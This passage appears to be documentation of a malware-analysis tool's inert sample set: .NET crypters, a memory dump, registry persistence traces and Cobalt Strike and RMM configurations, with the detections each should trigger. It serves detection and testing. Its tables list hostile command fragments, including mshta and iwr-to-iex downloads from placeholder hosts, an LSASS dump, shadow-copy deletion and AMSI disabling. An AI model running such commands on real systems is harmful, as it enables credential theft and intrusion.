| `dotnet/sample_dotnet_bitmap_loader.exe` | `InvoiceGallery` 3.0.1.0, the **steganographic Bitmap loader** of many AgentTesla / Formbook campaigns: the `.resources` entry `Gallery` is a serialized `System.Drawing.Bitmap` (an uncompressed **BMP** carved inside the entry's own bounds), followed by an innocent PNG `Logo` that must not be mistaken for it (the real loader b81e4c09… is built the same way). Its pixels, read column by column (R, G, B) and XOR-ed with the literal `4417290360015521`, are an inert PE stub (trimmed to the end of its last section). **Resources**: *hidden exe in pixels* → nested child `…Gallery.pixels.exe`; finding *PE hidden in the pixels of the Bitmap* (high, T1027.003). **Methods of interest**: `Gallery::Decode` first (*stego* — `GetPixel`, `Color.get_R/G/B`, `xor` — and *called by a loader*), then `Program::Main` (`ResourceManager.GetObject` → `Decode` → `Assembly.Load`). |
| `dotnet/sample_dotnet_confuser_constants.exe` | *InvoiceUpdater.exe* protected like **ConfuserEx's constants protection (Normal mode)**: its literals (the C2 URL `http://cdn-update.example.net/gate.php`, `203.0.113.47`, a mutex, a decoy file name, a Run key) are not in `#US` but in one encrypted `uint[]` — LZMA records XORed with a 16-word key derived by xorshift from a seed — and each use is `ldc.i4 <id>; call Get(uint)` with the id encoded as `(id * inv(k1)) ^ k2`. The .NET analysis reads the seed, the array and the decoder constants from the CIL and recovers the five literals statically, each with the method that uses it (`dotnet:confuser_constants`); they become IOCs and C2 input. Inert: the bodies only load constants. |
| `dotnet/sample_dotnet_confuser_mutated.dll` | *InvoiceInjector.dll* protected like **mutated ConfuserEx builds** (the .NET injector of the DarkCloud chain): no literal in #US; `<Module>.cctor` control-flow flattened (a `switch` on a state number, `mul` / `xor` to the next block) with the xorshift key derivation, the block decryption, `Buffer.BlockCopy` and an LZMA stream with a 32-bit size inline; the getter checks `GetCallingAssembly() == GetExecutingAssembly()`; call sites put a `br.s` between the id and the call; it also `Assembly.Load`s a small embedded assembly (MZ stub). Expected: **.NET** — *ConfuserEx constants protection decrypted by CIL emulation: 11 literal(s) recovered, 1 embedded assembly out* (`…\\RegAsm.exe`, `WriteProcessMemory`, `Wow64SetThreadContext`, `COR_ENABLE_PROFILING`, `factura_2026-0187_inj`); **Nested** — `confuser_assembly_1.dll` with the recipe `ConfuserEx module initializer (CIL emulation) → LZMA → Assembly.Load`; **C2** — *protected with ConfuserEx, but its constants were decrypted statically* with the strings. On *Decompile* (no de4dot needed), the own clean-up rebuilds `<Module>.cctor`'s flattened control flow: 7-case `switch` dispatcher gone, blocks in execution order (keystream loop → XOR loop → `BlockCopy` → `Decompress` → `Assembly.Load`), 474 → 291 bytes of IL. |
| `dotnet/sample_dotnet_confuser_expr.dll` | The same *InvoiceInjector* as `sample_dotnet_confuser_mutated.dll`, with ConfuserEx's control flow in **Expression-predicate** mode: the dispatcher turns each block's value into the state with an IL expression (`stloc t; ldloc t; ldc A; mul; ldc B; add`) instead of `ldc K; xor`. The own clean-up evaluates the expression and rebuilds `<Module>.cctor` in execution order (484 → 291 bytes of IL); the CIL emulation finds the same embedded assembly before and after. Inert. |
| `dotnet/sample_dotnet_confuser_branchy.dll` | *InvoiceLoader*: the same flattened `<Module>.cctor` as `sample_dotnet_confuser_mutated.dll` with the shapes real ConfuserEx builds add — a branch before the dispatcher, an if / else whose two arms push their value (`ldc; dup`) and meet on a shared `pop; br head`, and a loop that re-enters its block with a second state. The own clean-up rebuilds it in execution order (469 → 301 bytes of IL); the CIL emulation finds the same embedded assembly before and after. Inert. |
| `dotnet/sample_dotnet_confuser_proxy.dll` | *InvoiceLoader.dll*: the same mutated ConfuserEx constants, but the getter has **no call site**: `Main` builds a `Func<uint, string>` over it (`ldftn` + delegate `.ctor`) and calls `Invoke` (a reference proxy). Among the constants, a 3DES key and IV in base64 and the payload (base64 of 3DES-CBC of an MZ stub), as the DarkCloud chain's injector keeps the stealer. Expected: **.NET** — 7 literals, *reached through proxies / delegates*; **Nested** — `confuser_payload_1.bin` (PE) with the recipe `ConfuserEx constants (CIL emulation) → base64 → 3des-cbc(key …, iv 30313837…)`. |
| `dotnet/sample_dotnet_resource_strings.dll` | *InvoiceValidation.dll*, a crypter stage whose strings are a .NET Reactor-like table: an embedded resource, AES-128-CBC (key MD5 of a passphrase, IV zero), read on first use with `GetManifestResourceStream` + `BinaryReader` + `RijndaelManaged`; each string `[length][UTF-8]` at an offset, reached only through a `Func<int, string>` delegate. Expected: **.NET** — *string decoder (CIL emulation)*, 7 strings: the next stage's resource name, its passphrase, a Defender exclusion command, `RegAsm.exe`. |
| `dotnet/sample_dotnet_packed_array.exe` | *InvoiceJoiner.exe*, a .NET packer: the payload is a 20 KB **static array** (RC4, the 16-byte key another static array) that `Main` decrypts in place with an RC4 written in CIL; three strings XORed with a per-call key (`Decode("…", k)`). Expected: **.NET** — *packer: … decrypted by the assembly's own code (CIL emulation)*, the three strings; **Nested** — `packed_payload_1.exe`, an inert Lumma-shaped stub whose domains the **C2** tab reads. |
| `dotnet/sample_dotnet_resource_payload.dll` | *InvoiceRules.dll*, a crypter stage whose payload is an **encrypted manifest resource** (`rules.dat`): a static `Open()` reads it (`GetManifestResourceStream` + `BinaryReader.ReadBytes`), XORs it with the bytes of a key string in its own CIL, trims it with `Array.Resize` and hands the PE to `Run(byte[])`. Expected: **.NET** — *packer: an encrypted resource, decrypted by the assembly's own code (CIL emulation) into 1 PE payload(s)*; **Nested** — `packed_payload_1.exe`, an inert Lumma-shaped stub whose domains the **C2** tab reads. |
| `dotnet/sample_dotnet_decompile.exe` | *InvoiceSyncAgent.exe*, marked as **Dotfuscator**-protected, whose prioritised methods hold a branch (`if (!string.IsNullOrEmpty(url))`), a download + `Assembly.Load` of `https://sync.invoice-agent.example/stage`, a Run-key write and a `Process.Start`. The .NET view → **Code (IL / C#)** shows their readable IL (`IL_000a: brfalse.s IL_000d`, calls by name); **Decompile** / **Decompile module** run ILSpy CLI on those methods only, after de4dot `--strtyp none` because an obfuscator was detected (Diagnostics → Retry `ilspy` / `de4dot` to provision them). Inert: the bodies only load constants. |
| `dotnet/sample_dotnet_obfuscated_names.exe` | The same invoice agent after a ConfuserEx-style *rename* pass: namespace, type, methods and fields named with invisible Unicode (zero-width / bidi / format characters) and a C# keyword (`do`), `ConfusedByAttribute` on the module. On *Decompile*, DocuTraceX's own renamer writes a copy with readable names (`ns0.Class0`, `method_0`, `field_0`, …) for ILSpy — no de4dot needed, on any platform; with de4dot provisioned the status line compares the obfuscated names each one leaves. **.NET** tab. |
| `dotnet/sample_dotnet_bitmap_stealer.exe` | The Bitmap loader above whose hidden **stage 2 is the AgentTesla-like stealer**: the .NET analysis takes the stage out of the pixels, and **C2** reads the stealer's AES-encrypted SMTP settings from it, showing the provenance — `… › Gallery › bitmap pixels: … XOR key … › …pixels.exe`. Objects derived from the sample (resources, pixels, stages, decrypted / hidden files) are scanned first, so a big extraction never pushes them out. |

## Process memory dumps (Components → Memory dump)

`memdump/sample_memdump_factura.dmp` is a Windows **minidump** (`MDMP`) of the
invoice-fraud loader after it ran, laid out like a procdump / Task Manager dump
(SystemInfo, MiscInfo with the PID, ModuleList, MemoryInfoList, Memory64List).
Everything in it is inert.

| What the dump holds | What DocuTraceX does |
|---|---|
| `C:\Users\invoice\AppData\Local\Temp\factura.exe` mapped at `0x400000` (a module) | carved and rebuilt to file layout (sections copied back to their file offsets) |
| `C:\Windows\System32\ntdll.dll` (a system module) | listed, **not** carved |
| the inert XWorm client in clear on the managed heap, flat and not page-aligned (the `byte[]` handed to `Assembly.Load`) | carved as it is → `unbacked_2a40018.exe`; the **C2** tab reads its XWorm config |
| a stub PE mapped by hand in private RWX memory (reflective injection) | rebuilt to file layout → `unbacked_5b10000.dll` |
| private RWX memory with no PE header (the inert Metasploit exec shellcode) | saved as `exec_private_6c20000.bin`; the **C2** tab reads the command |

Findings: *Process memory dump of factura.exe (PID 4812)* (info), *2 PE image(s)
in memory that no module on disk backs* (high, T1620) and *1 private executable
region without a PE header, RWX* (medium). The carved files are **Nested** objects.

With real samples, the crypter's work is already undone in a dump: run the
sample in the lab VM, dump the process once it has unpacked (`procdump -ma <pid>`,
or Task Manager → *Create dump file*; a *full* dump, because mini dumps carry no
memory), and upload the `.dmp`. DocuTraceX itself never runs anything.

## Registry (the Registry tab)

Three inert samples of what an invoice-fraud dropper leaves in the registry. Both are
loaded into the case's registry database (`results/registry.duckdb`), checked by the
registry rules, and can be browsed, searched and queried with SQL from the
**Registry** tab (and the `query_registry` AI / MCP tool) without re-parsing.

`registry/sample_persistence.reg` is a `.reg` export (UTF-16, as regedit writes it):

| What it sets | Finding |
|---|---|
| `HKCU\…\CurrentVersion\Run` `FacturaSync` = `powershell.exe -w hidden -nop -enc …` | *Autorun entry … with a suspicious command* (high, T1547.001) |
| a Defender path exclusion for `C:\Users\Public\Facturas` | *Microsoft Defender exclusion* (high, T1562.001) |
| `WDigest\UseLogonCredential` = 1 | *WDigest keeps clear-text passwords in memory* (high, T1003.001) |
| `HKCU\Software\Classes\ms-settings\shell\open\command` (fodhelper) | *Per-user handler of an auto-elevating program* (high, T1548.002) |
| IFEO `sethc.exe` → `Debugger` = `cmd.exe` (Sticky Keys) | *Image File Execution Options debugger* (high, T1546.012) |
| an inert self-signed *Grupo Ejemplo Root CA* added to `SystemCertificates\Root` | *Certificate added to a trusted root / publisher store* (high, T1553.004), with its subject |
| an `MZ` stub kept in a `REG_BINARY` value, `cdn-update.example.net` / `198.51.100.23` in a `REG_MULTI_SZ` | *payload(s) stored in registry values* (high, T1027.011) — carved as a **Nested** object |
| `[-HKCU\Software\GrupoEjemplo\OldVersion]` | kept as a deleted key (`op = delete`) |

`registry/sample_NTUSER.DAT` is a user hive (regf, built by `scripts/regkit.py`) mounted
as `HKCU`, with ordinary keys around:

| What it holds | Finding |
|---|---|
| `Run` `InvoiceViewer` = `mshta.exe https://cdn-update.example.net/…/view.hta` (next to a benign OneDrive entry, not flagged) | *Autorun entry … with a suspicious command* (high) |
| a CLSID `InprocServer32` under `HKCU\Software\Classes` → `C:\Users\Public\Facturas\vwr.dll` | *COM server registered per user* (medium, T1546.015) and *COM server in a user-writable folder* (high) |
| `Environment\UserInitMprLogonScript` | *Logon script (UserInitMprLogonScript)* (high, T1037.001) |
| `Internet Settings` proxy `198.51.100.7:8080` | *Proxy / PAC set for the user* (medium, T1090) |
| a base64 `MZ` stub in a `REG_SZ` value | *payload(s) stored in registry values* (high) — carved; *Long base64 blob* (low) |
| UserAssist: `C:\Users\Public\Facturas\sync.exe` run 3 times (last 2025-11-07 14:41), next to `explorer.exe` | **Artifacts → user_assist** (ROT13 decoded, run count, last run) and the Timeline |
| TypedPaths `\\198.51.100.23\facturas`, WordWheelQuery `factura 0613` | **Artifacts → typed_paths / word_wheel_query**; with the RECmd batch files, bookmarks and the *User Activity* catalogue |
| a Run value named `\0InvoiceHelper` (a NUL first: regedit cannot show it) running `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication "…` | *Key or value name with a NUL…* (high, T1564) and *Autostart running script code through a LOLBin (Poweliks-style)* (high, T1218.011) |
| deleted on clean-up, still in free cells: key `Software\GrupoEjemplo\Instalador` (`setup.exe`, a download URL) and a Run value `FacturaSync` (encoded PowerShell) | Browse shows them as **recovered**; *Deleted key / value … pointing at a script host, a URL or a user-writable folder* (medium) |

`registry/sample_system_tampering.reg` goes after the machine (HKLM) and the less common
autostarts. Each technique sits next to the ordinary value it imitates, which must stay quiet:

| What it sets | Finding |
|---|---|
| `Windows NT\CurrentVersion\Windows` `Load` → `C:\ProgramData\GrupoEjemplo\fsync.exe` | *Windows Load / Run value* (high, T1547.001) |
| Active Setup `StubPath` = `mshta.exe https://cdn-update.example.net/…` (next to an `ie4uinit.exe` one, not flagged) | *Active Setup StubPath* (high, T1547.014) |
| `BootExecute` = `autocheck autochk *` + `fsync.exe` (the default line alone is not flagged) | *Session Manager BootExecute* (high, T1547) |
| `Session Manager\AppCertDlls` | *AppCertDLLs* (high, T1546.009) |
| print monitor `Factura Port` → `C:\ProgramData\…\fmon.dll` (next to `tcpmon.dll`, not flagged) | *Print monitor / print processor DLL with a path* (high, T1547.010) |
| `Command Processor\AutoRun` | *Command Processor AutoRun* (high, T1546) |
| service `FactSvcHlp` *Windows Helper Service*, `ServiceDll` in ProgramData; service `FactUpd` in AppData | *Service DLL outside System32* (high), *Service named like a Windows component* (medium, T1036.004), *Service image path* (high, T1543.003) |
| an IFEO `Debugger` = `vsjitdebugger.exe` | not flagged (a debugger) |
| a TypeLib `win32` = `script:https://…/tl.sct` | *COM / TypeLib registration that runs a scriptlet* (high, T1546.015) |
| `txtfile\shell\open\command` = `wscript.exe … open.vbs` | *File association / protocol handler command* (high, T1546.001) |
| `EnableScriptBlockLogging` = 0, `Windows Script\Settings\AmsiEnable` = 0 | *PowerShell logging turned off* (high, T1562.002), *AMSI turned off* (high, T1562.001) |
| a `[char]87+[char]114…` script, a staged base64 configuration, a `CommandLineEventConsumer` text | *Obfuscated script code* (medium, T1027), *Long base64 blob* (low), *WMI event consumer text* (high, T1546.003) |
| `HKCU\Software\Classes\.lockbit` and a path to `factura_0613.xlsx.lockbit` | *File extension of a known ransomware family* / *Path to a file with a known ransomware extension* (high, T1486) |

`registry/sample_machine_hives.zip` holds the SYSTEM, SOFTWARE and NTUSER.DAT of one invented
machine (`FACT-PC01/…` paths, as collected). Read together they give the **Machine** box of the
Registry tab: computer `FACT-PC01`, Windows 11 Pro 24H2 build 26100 installed 2025-01-10, time
zone *Romance Standard Time* (UTC+1, with a switch to show every time in local time), control set
`ControlSet001`, last shutdown, the user profiles, and the NTUSER's owner `facturacion (S-1-5-21-…-1001)`.
The SYSTEM hive also has an auto-start service in `C:\Users\Public` (*Service image path*, high).

`registry/sample_commands.reg` holds the command lines an intruder leaves in values (a task's
action, a tool's configuration, a staged step), one per family of the command rules:

| Values | Finding |
|---|---|
| `Paso01`–`Paso09`: comsvcs MiniDump of LSASS, ntdsutil IFM, `vssadmin delete shadows`, regsvr32 squiblydoo, Kerberoasting, `net localgroup administrators … /add`, `reg save HKLM\SAM`, `schtasks /create … powershell`, a Cobalt Strike default pipe | *Value holding a high-signal attack command* (high) — one indicator is enough |
| `Paso10`–`Paso14`: certutil + attrib, whoami + net user + nltest, rclone + Compress-Archive, chisel + portproxy, wevtutil + taskkill MsMpEng; and `FacturaRecon` in the Run key (cmd redirect + whoami + tasklist) | *Value combining two or more suspicious command techniques* — medium, **high** because one sits in an autostart key |
| `Nota` = `whoami` | nothing: one medium indicator alone |
| `SCCM`, `Defender` (CCM / MpCmdRun) | cleared by the allowlist (listed as info, no finding) |

`registry/sample_baseline_SYSTEM` and `registry/sample_baseline_Amcache.hve` (load both): what a
clean Windows ships and the rules must **not** flag, next to one real trace each.

| In the hive | Result |
|---|---|
| `SafeBoot\Minimal` with Windows' services and drivers (`AppMgmt`, `acpiex`, `Ahcache`, `WinDefend`, `Base`) and a vendor agent in Program Files | nothing |
| `SafeBoot\Minimal\FacturaSvc`, its service in `C:\Users\Public\Facturas` | *Service added to Safe Mode boot…* (high) and *Service image path* (high) |
| Autologgers `SQMLogger`, `RdrLog`, `PEAuthLog` with `Start = 0` | nothing (they ship that way) |
| Autologger `EventLog-Security` with `Start = 0` | *Event log / ETW autologger turned off* (high) |
| `WinDefend` / `MDCoreSvc` in `ProgramData\Microsoft\Windows Defender\Platform`, `acpiex.sys` | nothing |
| `mpssvc\Parameters\AppCs` values named with NUL-joined SIDs | nothing |
| Free cells: a garbled name, an MUI string (`@…icsvc.dll,-901` = "PowerShell Direct…") | nothing |
| Free cells: `FacturaSync` = a hidden PowerShell command | *Deleted key / value… pointing at a script host* (medium) |
| Amcache free cells: a `.bat` shortcut target, a publisher URL | nothing (Amcache rewrites itself) |
| `Services\UCPD\DR` (Windows' base64 rules) · Amcache `Windows PowerShell (x86).lnk` shortcut | not carved as payloads |

`registry/sample_rmm_SYSTEM`, `sample_rmm_SOFTWARE`, `sample_rmm_NTUSER.DAT` and `sample_rmm_Amcache.hve`
(load the four): remote-access tools in the registry.

| In the sample | Result |
|---|---|
| AnyDesk run from `C:\Users\Ana\Downloads` (BAM with its last run, MUICache, Amcache) and a firewall rule letting it in | *RMM: AnyDesk — executed, allowed · portable* (high), the traces as a timeline |
| `C:\Users\Public\soporte.exe`: Amcache says original `rutserv.exe`, product Remote Utilities; the task `\ActualizarFacturas` runs it | *RMM: Remote Utilities — … renamed; launched by a scheduled task* (high) |
| TeamViewer in Program Files: service, Uninstall entry, `SOFTWARE\TeamViewer` | *RMM: TeamViewer — persistence, installed* (medium) |
| Acrobat (publisher Adobe), a `setup.exe` in Downloads, Windows' defrag task | nothing |

`registry/sample_more_rules.reg` with `registry/sample_more_SOFTWARE`, `registry/sample_more_BCD` and
`registry/sample_more_SAM` (load the four): one trace per rule for Office, hiding, protections turned off, remote access, other
persistence and commands typed by hand, next to what Windows / Office ships.

| In the sample | Result |
|---|---|
| Word `VBAWarnings = 1`, `AccessVBOM = 1`; Excel Protected View off (Excel's `VBAWarnings = 2` is the default) | *Office macro / Protected View security weakened* (high) |
| Trusted Locations: `%APPDATA%\Microsoft\Templates`, Office's Program Files, XLSTART (defaults) · `D:\Proyectos\Plantillas` · `C:\Users\Public\Facturas` | *Office Trusted Location added* — high, only `Public\Facturas` shown |
| `AllowNetworkLocations = 1` | *Office trusts network locations* (medium) |
| `UserList`: `soporte_facturas = 0` (and Windows' `WDAGUtilityAccount`) | *Account hidden from the sign-in screen* (high) — only `soporte_facturas` |
| `SHOWALL\CheckedValue = 0`, `NoFolderOptions = 1` | *Explorer prevented from showing hidden files…* (medium) |
| `Sysmon64` `Start = 4` (`WdFilter` `Start = 0` is the default) | *Security or logging service disabled* (high) |
| `VSS` `Start = 4`, `DisableSR = 1`, BCD `recoveryenabled = No` and `bootstatuspolicy = IgnoreAllFailures` (another BCD entry with recovery on) | *Backup / restore / recovery disabled* (high) |
| `wuauserv` `Start = 4`, `NoAutoUpdate = 1` | *Windows Update turned off* (medium) |
| `EnableSmartScreen = 0`, `SmartScreenEnabled = Off` | *SmartScreen turned off* (medium) |
| Defender's AMSI provider key in free cells (a third-party provider stays) | *Defender's AMSI provider deleted* (high) |
| HKLM execution policy `Bypass` (HKCU `RemoteSigned`) | *PowerShell execution policy…* (medium) |
| `AnyDesk` service and Uninstall entry (`Contoso Invoicing` is not RMM) | *RMM: AnyDesk — persistence, installed* (medium) |
| `Shadow = 2` · RDP on 3390 · `LocalAccountTokenFilterPolicy = 1` · WinRM `AllowBasic` / `AllowUnencryptedTraffic` | *RDP shadowing…* (high) · *RDP on a non-standard port* · *Remote UAC filtering off* · *WinRM…* (medium) |
| `portproxy` `0.0.0.0/4489 → 192.0.2.10/3389` | *Port forwarding set with netsh portproxy* (high) |
| Point and Print `NoWarningNoElevationOnInstall = 1`, `UpdatePromptSettings = 2` | *Point and Print without warning…* (high) |
| Terminal Server Client `srv-facturas.grupoejemplo.example` | listed (RDP connections made from this account) |
| Time provider `FacturaTime` in `C:\ProgramData\GrupoEjemplo` (`NtpClient` is Windows') | *Time provider DLL outside System32* (high) |
| `AppCompatFlags\Custom\facturas.exe` | *Application shim database installed* (medium) |
| TaskCache `ActualizarFacturas` without `SD` (two tasks with it) | *Scheduled task without a security descriptor* (high) |
| Winlogon `DefaultPassword`, a WinSCP session password, a RealVNC password (an empty PuTTY proxy password is left out) | *Password stored in the registry* (high) |
| Winlogon `mpnotify` · `ProviderOrder` with `FacturaNP` (`HwOrder` is Windows') | *Winlogon mpnotify program* (high) · *Network provider not from Windows…* (medium) |
| SAM: `soporte$` (and `Administrador`, `Invitado`) | *Local account whose name ends in $* (high) |
| `RemoteRegistry` `Start = 2` · `SubmitSamplesConsent = 2`, `TamperProtection = 4` | *Remote Registry…* · *Defender cloud protection… off* (medium) |
| RunMRU: a ClickFix paste (`powershell -w h … iwr … \| iex # I am not a robot…`), `notepad`, a share · TypedPaths: a FileFix paste, `C:\Users\Public\Documents` | *Typed in the Run dialog / Explorer address bar* — high, the two pastes only |

**A machine-sized sample (generated on demand, not in `samples.zip`).** For a feel of a real
case — and of the times — the generator writes the hives of an ordinary Windows 11 machine used
for a year: SOFTWARE ~81 MB, SYSTEM ~19 MB, NTUSER.DAT ~6 MB, UsrClass.dat ~4 MB (about 380 000
keys and 690 000 values: COM classes and interfaces, file associations, servicing packages,
event-log channels, installed programs, services and drivers in two control sets, device
enumeration, BAM, ShimCache, UserAssist, MRUs, CloudStore blobs…). Invented and inert, with the
invoice-fraud traces hidden among them: a Run entry with an encoded command, a Defender exclusion,
a service and a COM server in user-writable folders, WDigest, the dropper in UserAssist / BAM /
ShimCache, and a deleted service key and Run value in free cells.

    python scripts/samplegen.py --large-registry            # samples/registry/registry_large_machine.zip
    python scripts/samplegen.py --large-registry DIR --scale 0.5

The zip (~25 MB, password `infected`) keeps the collection layout (`FACT-PC01/Windows/System32/config/…`,
`FACT-PC01/Users/facturacion/…`). Uploaded as is, the Registry tab loads it in about half a
minute, with the Machine box, 8 findings and the decoded artifacts.

Try in the SQL tab: `SELECT "key", name, data FROM vals WHERE regexp_matches(data, 'powershell|mshta', 'i')`.

## FLOSS and capa: speed

FLOSS and capa are Mandiant's **Python libraries** on the portable Python (no
floss.exe / capa.exe): both start by building a vivisect analysis of the whole binary,
and the first run **saves it** (`<cases>/.tools_cache/viv/`, the last 6 binaries), so
the next ones on the same binary — capa after FLOSS, FLOSS tight on the priority
functions, Deep FLOSS, a re-analysis — **load it** instead of analysing again (on a
large binary: minutes and GB saved). Try it with `windows-pe/sample_code_loader.exe`:
after the first analysis its `.viv` is in the cache, and capa (*connect to URL*, *encode
data using XOR*, *create HTTP request*) reuses it. To see a **PARTIAL** FLOSS run (a timeout
keeps the strings found so far instead of losing them), analyse the same sample with
`DOCUTRACEX_FLOSS_TIMEOUT=2`: the Binary tab's FLOSS line starts with *PARTIAL* and its
static strings (`facturas-cdn.example`…) still reach IOCs. To see the **fast analysis first, complete after**
flow (normally for binaries above 2 MB), analyse it with
`DOCUTRACEX_FLOSS_BACKGROUND_MB=0.001`: FLOSS and capa run in the background on the fast
analysis, then a *complete analysis* task follows, and the Binary tab's FLOSS / capa tabs
say what it added.

On each PE, FLOSS and capa run **at the same time** (two processes), and the PEs
of a nested batch (an MSI's kits, an archive's binaries, unpacked files…) are
**started ahead** on a small pool while the scan goes on, so their results are
usually ready when the PE triage reaches them. `DOCUTRACEX_TOOLS_PARALLEL`
binaries at once (default 2 — each one is two vivisect processes, memory-hungry;
never above CPUs − 1). Obviously packed PEs (an executable section near entropy 8),
PyInstaller bundles and files over 64 MB are not started ahead (the triage decides
whether their tools run at all). Also:
- **cache by SHA-256 across cases** (`<cases>/.tools_cache/`, keyed by the tool build
  and its options): re-analysing a case, or meeting the same DLL in another case, is instant;
- **libraries signed by a trusted publisher** (valid Authenticode — Microsoft, Python
  Software Foundation, Oracle, Google, Qt…: `python311.dll`, `vcruntime`, Qt…) are not
  analysed (`DOCUTRACEX_TOOLS_SKIP_TRUSTED=0` analyses them); a broken or untrusted
  signature never qualifies, so a side-loaded fake `vcruntime140.dll` still is;
- **large files** (> 15 MB, `DOCUTRACEX_FLOSS_LARGE_MB`): FLOSS without *tight strings*
  (the slowest part) on the whole file, decoded and stack strings kept. The tight strings are
  **not lost**: once the code analysis has ranked the functions, FLOSS runs again with
  `--only tight --functions …` on the **priority functions** only (the analyst's code with
  loops / XOR, best ranked first, up to 128 — `DOCUTRACEX_FLOSS_PRIORITY_FUNCS`), cached
  like the full run. They appear in **Code → Strings** and on their function as
  *FLOSS tight (priority functions)*, are mined for IOCs, and the Code summary counts them.
  For a file that matters, **Code → Strings → Full FLOSS (every function)** runs the
  complete FLOSS in the background (the tab can be left); the strings it adds show as
  *FLOSS tight (full run)*, and the run is cached, so re-analysing the case uses it
  (tight strings everywhere, IOCs included) instead of the lighter one.
  `windows-pe/sample_bloated_invoice.exe`, `windows-pe/sample_pyinstaller.exe` and the MSI / archive samples
  exercise the size limit; to see the priority pass on a small file, analyse
  `windows-pe/sample_code_loader.exe` (its XOR decode loop is a priority function) with
  `DOCUTRACEX_FLOSS_LARGE_MB=0`.

## Reports → Markdown (raw, for an LLM)

Next to the report, **Markdown (raw, for an LLM)** has one sub-tab per part of
the analysis — Summary, Findings (with marks), IOCs, Nested / stages, Decrypted,
Code (functions by priority + the pseudocode of the 25 best decompiled ones),
.NET (methods of interest, decrypted strings, resources), Machine Learning, C2,
Network checks and every module's raw JSON — each with **Copy** and **Download
.md**, plus **Download everything**. Same content the AI tools read, for when no
model is connected: paste it into any LLM or a ticket. Try it on the case of
`make_samples.dotnet_bitmap_loader_exe(make_samples.dotnet_stealer_exe())`.

## AI tab and MCP: asking about the code of a case

The AI chat (your OpenAI-compatible / LiteLLM endpoint, or a local one) and the
MCP server (`python -m docutracex.mcp_server`) share read-only tools. Besides
findings, IOCs, modules and network checks they reach the deep analyses:
`list_code_objects` → `list_functions` (by priority / behaviour) →
`get_function` (pseudocode, disassembly, callers, callees, strings; for .NET the
calls, literals, static arrays and what the method decrypts), `get_decrypted`
(everything decrypted statically, with the routine), `get_nested_tree` (stages
and how each was obtained) and `get_ml` (scores, unusual-for-the-model, similar
objects in other cases). Try on `make_samples.dotnet_bitmap_loader_exe(make_samples.dotnet_stealer_exe())`:
"¿qué descifra el método Main del stealer?" → `smtp.billing-portal.example`,
`accounts@billing-portal.example`, `587`; on `windows-pe/sample_code_loader.exe`:
"¿qué hace la función de red?" → its pseudocode with `InternetOpenUrlA` and the C2 URL.
The model must support tool calling; answers are trimmed to fit its context.

## YARA, Machine Learning and C2: choosing the objects

The three tabs have **Objects to scan** under the case selector: every object of
the case (the original and everything extracted, unpacked, decrypted or carved —
named by its nested chain) with a checkbox, a filter, *All / None / Only the shown
ones* and one button per type (PE, image…). A run covers the ticked objects only
and **keeps the previous results of the others**; nothing ticked → nothing runs,
all ticked → the whole case, as before. Objects are scanned **in parallel**
(YARA in threads, C2 in worker processes, ML in a few scoring processes; up to
CPUs − 1, `DOCUTRACEX_SCAN_WORKERS` overrides). Try it on
`make_samples.dotnet_bitmap_loader_exe(make_samples.dotnet_stealer_exe())`: tick
only `…Gallery.pixels.exe` in C2 → *AgentTesla-like stealer*, SMTP
`smtp.billing-portal.example`; then only the original → the stealer's config stays.

## C2 / Beacons tab

The **`c2/`** folder of `samples.zip` has one sub-folder per implant family the tab
reads. They are inert: the beacon and the stager are a configuration block and
code *fragments* inside an `MZ` + text stub (nothing that can run), and the RATs
are binkit stubs whose only code is `ret`. Their configurations use the real
formats, so the extractors read them exactly as they would a real sample. Built
by `c2_samples()` in `scripts/make_samples.py`; the C2 values are the
campaign's (`cdn-update.example.net`, `203.0.113.47`).

| Sample | Family | How it is stored | What comes out |
| --- | --- | --- | --- |
| `c2/cobaltstrike/sample_cs_beacon.bin` | Cobalt Strike | TLV config XOR 0x2e (4.x), as in a memory dump | HTTPS beacon to `cdn-update.example.net:443`, GET/POST URIs, user agent, 45 s / 25 % sleep, pipe `\\.\pipe\factura_sync_%x`, spawn-to, watermark `20260187`; Host header `billing-portal.example` → **domain fronting** note; RSA key (inert modulus) for dissect.cobaltstrike |
| `c2/rmm/sample_rmm_screenconnect.msi` | RMM: ScreenConnect | trojanised-installer shape: an MSI whose CustomAction launches the ScreenConnect client (`Binary.ScreenConnect`, inert stub) with `?e=Access&y=Guest&h=relay.invoice-support.example&p=8041` | **RMM** configuration: product, vendor, relay `relay.invoice-support.example:8041`, session type *Access* — finding `c2:rmm` (medium: legitimate software bound to someone's instance); the relay lands in the IOCs with the badge *RMM: ScreenConnect*. **Also in a normal analysis**, without running C2: every IOC extraction passes the objects through the RMM extractor (same finding id, so running C2 later does not duplicate it) |
| `c2/rmm/sample_rmm_lolrmm_only.exe` | RMM: GetScreen | inert MZ stub with the client's file name and the code-signing signer LOLRMM records | not in the built-in list: named **only once the LOLRMM catalogue is downloaded** (C2 view → *RMM / remote-access list → Refresh now*; it is also fetched on install and weekly) — *indicators* (product only, no instance), with *LOLRMM: GetScreen (RMM)* on the card |
| `c2/rmm/sample_rmm_client32.ini` | RMM: NetSupport Manager | `client32.ini` as fake-update kits drop it | gateway `198.51.100.61:443`, secondary `update-cdn.invoice-support.example:443`, GSK |
| `c2/cobaltstrike/sample_cs_trial_beacon.bin` | Cobalt Strike | same HTTPS beacon, watermark `0` | **known watermark**: `0 — trial / no licence…` on the card, and it is not used to link cases (a shared licence is no fingerprint); 1768.py's *Version (guess)* is labelled as inferred, not read from the beacon. When dissect.cobaltstrike already reads the configuration, 1768.py runs once (no `-x` / `-e` retries). **Your own shared list** (C2 → *Shared watermarks and keys*): add `20260187 test kit` and search `sample_cs_beacon.bin` again — its watermark shows `— test kit (your list)` and stops linking cases; the same for its *Public key SHA-256* (copy it from the card). The rebuilt malleable profile has a **Download .profile** button |
| `c2/cobaltstrike/sample_cs_dns_beacon.bin` | Cobalt Strike | same, DNS beacon | C2 `ns1/ns2.billing-portal.example:53`; **DNS channel**: idle IP `198.51.100.9`, DNS sleep, subdomain prefixes `fct.` / `cdn.` / `api.` |
| `c2/cobaltstrike/sample_cs_smb_beacon.bin` | Cobalt Strike | same, SMB beacon | **peer-to-peer** beacon on `\\.\pipe\factura_sync_%x`: a complete configuration without an internet C2 |
| `c2/cobaltstrike/sample_cs_beacon.ps1` | Cobalt Strike | PowerShell payload template: base64 + gzip → `$var_code` base64 + XOR 35 | the PowerShell analysis decodes the XOR stage as **binary** (`decrypted_powershell-stage_*.bin`, recipe base64 → xor(0x23)); C2 finds the beacon in that child |
